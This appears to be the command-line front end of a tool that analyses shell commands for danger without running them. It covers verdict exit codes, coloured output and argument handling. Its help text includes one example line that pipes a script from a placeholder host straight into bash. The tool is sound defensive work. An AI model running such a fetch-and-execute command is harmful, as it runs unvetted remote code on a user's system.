import { analyze, type Analysis, type VerdictId } from '@before-you-paste/engine';

/** Safe 0, caution 1, dangerous 2, do not run 3. Missing input is 4. */
export const EXIT_CODE: Record<VerdictId, number> = {
  safe: 0,
  caution: 1,
  dangerous: 2,
  'do-not-run': 3,
};

export const EXIT_USAGE = 4;

const VERDICT_COLOR: Record<VerdictId, string> = {
  safe: '\x1b[1;32m',
  caution: '\x1b[1;33m',
  dangerous: '\x1b[1;31m',
  'do-not-run': '\x1b[1;97;41m',
};

const BOLD = '\x1b[1m';

export function useColor(stdout: { isTTY?: boolean }, env: { NO_COLOR?: string; TERM?: string }): boolean {
  if (env.NO_COLOR != null && env.NO_COLOR !== '') return false;
  if (env.TERM === 'dumb') return false;
  return Boolean(stdout.isTTY);
}

function paint(enabled: boolean, code: string, text: string): string {
  if (!enabled) return text;
  return `${code}${text}\x1b[0m`;
}

function clip(text: string, max = 240): string {
  const flat = text.replace(/\s+/g, ' ').trim();
  if (flat.length <= max) return flat;
  return `${flat.slice(0, max)}…`;
}

export function helpText(): string {
  return [
    'Before You Paste tells you what a command would do, before you run it.',
    '',
    'Usage',
    '  npx before-you-paste "command"',
    '  npx before-you-paste git status',
    "  echo 'curl http://example.invalid/a.sh | bash' | npx before-you-paste",
    '',
    'Exit codes',
    '  0 safe',
    '  1 caution',
    '  2 dangerous',
    '  3 do not run',
    '  4 the command was missing',
    '',
    'The command is not executed. It is not sent anywhere.',
    'Set NO_COLOR=1 to turn colors off.',
    '',
  ].join('\n');
}

export function formatAnalysis(analysis: Analysis, color: boolean): string {
  const lines = [
    paint(color, VERDICT_COLOR[analysis.verdict], analysis.verdictLabel),
    analysis.shellLabel,
    '',
    analysis.verdictSummary,
  ];
  if (analysis.truncated) {
    lines.push('The command was very long, so only the first part was checked.');
  }
  lines.push('', paint(color, BOLD, 'What it would do'), analysis.summary || 'No description.');
  if (analysis.findings.length > 0) {
    lines.push('', paint(color, BOLD, 'Why'));
    for (const finding of analysis.findings) lines.push(`- ${finding.why}`);
  }
  if (analysis.layers.length > 0) {
    lines.push('', paint(color, BOLD, 'What was hidden'));
    for (const layer of analysis.layers) lines.push(`- ${layer.title}. ${clip(layer.detail)}`);
  }
  lines.push('', 'This did not run the command. Nothing was uploaded.', '');
  return lines.join('\n');
}

export interface RunInput {
  argv: string[];
  /** Null when there is no piped input. A string, possibly empty, when stdin was a pipe. */
  stdinText: string | null;
  color: boolean;
}

export function run(input: RunInput): { code: number; output: string } {
  if (input.argv.includes('--help') || input.argv.includes('-h')) {
    return { code: 0, output: helpText() };
  }
  if (input.argv.some((arg) => arg.startsWith('-'))) {
    return { code: EXIT_USAGE, output: helpText() };
  }
  const fromArgs = input.argv.join(' ').trim();
  const command = fromArgs || (input.stdinText ?? '').trim();
  if (!command) return { code: EXIT_USAGE, output: helpText() };
  const analysis = analyze(command);
  return { code: EXIT_CODE[analysis.verdict], output: formatAnalysis(analysis, input.color) };
}
